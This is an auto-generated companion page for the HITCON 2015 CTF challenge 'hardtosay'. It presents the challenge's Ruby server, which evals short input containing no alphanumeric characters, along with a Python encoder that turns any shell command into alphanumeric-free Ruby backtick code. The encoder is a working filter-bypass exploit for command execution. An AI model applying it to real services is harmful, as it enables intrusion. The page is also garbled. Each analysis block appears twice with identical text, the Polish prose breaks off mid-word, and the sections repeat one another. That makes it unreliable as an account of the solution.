# misc 200 hardtosay

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9E01E23D87E43DDE`
> Repository: p4-team/ctf
> Original path: 2015-10-18-hitcon/misc_200_hardtosay/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2015-10-18-hitcon/misc_200_hardtosay/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2015 10 18 Hitcon
**Difficulty:** 

## Description

Ruby on Fails. FLAG1: nc {target_ip} 9001 FLAG2: nc {target_ip} 9002 FLAG3: nc {target_ip} 9003 FLAG4: nc {target_ip} 9004 hard_to_say-151ba63da9ef7f11bcbba93657805f85.rb

## Concept

Ruby on Fails. FLAG1: nc {target_ip} 9001 FLAG2: nc {target_ip} 9002 FLAG3: nc {target_ip} 9003 FLAG4: nc {target_ip} 9004 hard_to_say-151ba63da9ef7f11bcbba93657805f85.rb

## Objective

Reproduce the documented solution for misc 200 hardtosay and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PL
- PL (command 2)
- ENG version
- ENG version (command 2)

## Tools

netcat, python, file

## Phases

### analysis: PL

ENG Dostajemy taki kod: Jak widać pobiera on od użytkownika kod, i evaluje go - ale tylko pod warunkiem że nie zawiera znaków alfanumerycznych i jest odpowiednio krótki. Są cztery serwery z zadaniem - każdy z nich przyjmuje mniej znaków. Pierwszy 1024, drugi 64, trzeci 36, a czwarty tylko 10. Za pokonanie każdego dostajemy 50 punktów. Najlepszym rozwiązaniem na jakie wpadliśmy na początku to wykonanie operacji na shellu za pomocą backticków ( ) i interpolowania stringów. Opieramy się tutaj na ki

```ruby
#!/usr/bin/env ruby

fail 'flag?' unless File.file?('flag')

$stdout.sync = true

limit = ARGV[0].to_i
puts "Hi, I can say #{limit} bytes :P"
s = $stdin.gets.strip!

if s.size > limit || s[/[[:alnum:]]/]
  puts 'oh... I cannot say this, maybe it is too long or too weird :('
  exit
end

puts "I think size = #{s.size} is ok to me."
r = eval(s).to_s
r[64..-1] = '...' if r.size > 64
puts r
```

### analysis: PL (command 2)

ENG Dostajemy taki kod: Jak widać pobiera on od użytkownika kod, i evaluje go - ale tylko pod warunkiem że nie zawiera znaków alfanumerycznych i jest odpowiednio krótki. Są cztery serwery z zadaniem - każdy z nich przyjmuje mniej znaków. Pierwszy 1024, drugi 64, trzeci 36, a czwarty tylko 10. Za pokonanie każdego dostajemy 50 punktów. Najlepszym rozwiązaniem na jakie wpadliśmy na początku to wykonanie operacji na shellu za pomocą backticków ( ) i interpolowania stringów. Opieramy się tutaj na ki

```python
def encode(cmd):
    out = """a1 = $$/$$
    a2 = a1+a1
    a4 = a2+a2
    a8 = a4+a4
    a16 = a8+a8
    a32 = a16+a16
    a64 = a32+a32
    """

    ss = []
    for c in cmd:
        cc = ord(c)
        vs = []
        for b in range(8):
            if (2**b) & ord(c):
                vs.append('a'+str(2**b))
        ss.append('(' + '+'.join(vs) + ")")
    s = '(""<<' + '<<'.join(ss) + ")"

    end = "`#{" + s + "}`"

    start = out + end

    varnames = ['_'*i for i in range(1,10)][::-1]

    start = start.replace('a64', varnames.pop())
    start = start.replace('a32', varnames.pop())
    start = start.replace('a16', varnames.pop())
    start = start.replace('a8', varnames.pop())
    start = start.replace('a4', varnames.pop())
    start = start.replace('a2', varnames.pop())
    start = start.replace('a1', varnames.pop())
    start = ';'.join(start.split('\n'))
    return start

import sys
print encode(sys.argv[1])
```

### analysis: ENG version

We get the code: As can be seen, it gets data from the use and evaluates it with eval(), but only if it doesn't contain any alphanumerical characters and is short enough. There are 4 instances of the task - each one accepts less characters. First 1024, second 64, third 36 and last one only 10. For beating each one we get 50 points. The best solution we came up with initially was executing shell operations with ( ) and string interpolation. We use here some numerical values that are accesible in

```ruby
#!/usr/bin/env ruby

fail 'flag?' unless File.file?('flag')

$stdout.sync = true

limit = ARGV[0].to_i
puts "Hi, I can say #{limit} bytes :P"
s = $stdin.gets.strip!

if s.size > limit || s[/[[:alnum:]]/]
  puts 'oh... I cannot say this, maybe it is too long or too weird :('
  exit
end

puts "I think size = #{s.size} is ok to me."
r = eval(s).to_s
r[64..-1] = '...' if r.size > 64
puts r
```

### analysis: ENG version (command 2)

We get the code: As can be seen, it gets data from the use and evaluates it with eval(), but only if it doesn't contain any alphanumerical characters and is short enough. There are 4 instances of the task - each one accepts less characters. First 1024, second 64, third 36 and last one only 10. For beating each one we get 50 points. The best solution we came up with initially was executing shell operations with ( ) and string interpolation. We use here some numerical values that are accesible in

```python
def encode(cmd):
    out = """a1 = $$/$$
    a2 = a1+a1
    a4 = a2+a2
    a8 = a4+a4
    a16 = a8+a8
    a32 = a16+a16
    a64 = a32+a32
    """

    ss = []
    for c in cmd:
        cc = ord(c)
        vs = []
        for b in range(8):
            if (2**b) & ord(c):
                vs.append('a'+str(2**b))
        ss.append('(' + '+'.join(vs) + ")")
    s = '(""<<' + '<<'.join(ss) + ")"

    end = "`#{" + s + "}`"

    start = out + end

    varnames = ['_'*i for i in range(1,10)][::-1]

    start = start.replace('a64', varnames.pop())
    start = start.replace('a32', varnames.pop())
    start = start.replace('a16', varnames.pop())
    start = start.replace('a8', varnames.pop())
    start = start.replace('a4', varnames.pop())
    start = start.replace('a2', varnames.pop())
    start = start.replace('a1', varnames.pop())
    start = ';'.join(start.split('\n'))
    return start

import sys
print encode(sys.argv[1])
```

## Source

- Repository: `p4-team/ctf`
- Path: `2015-10-18-hitcon/misc_200_hardtosay/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2015-10-18-hitcon/misc_200_hardtosay/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
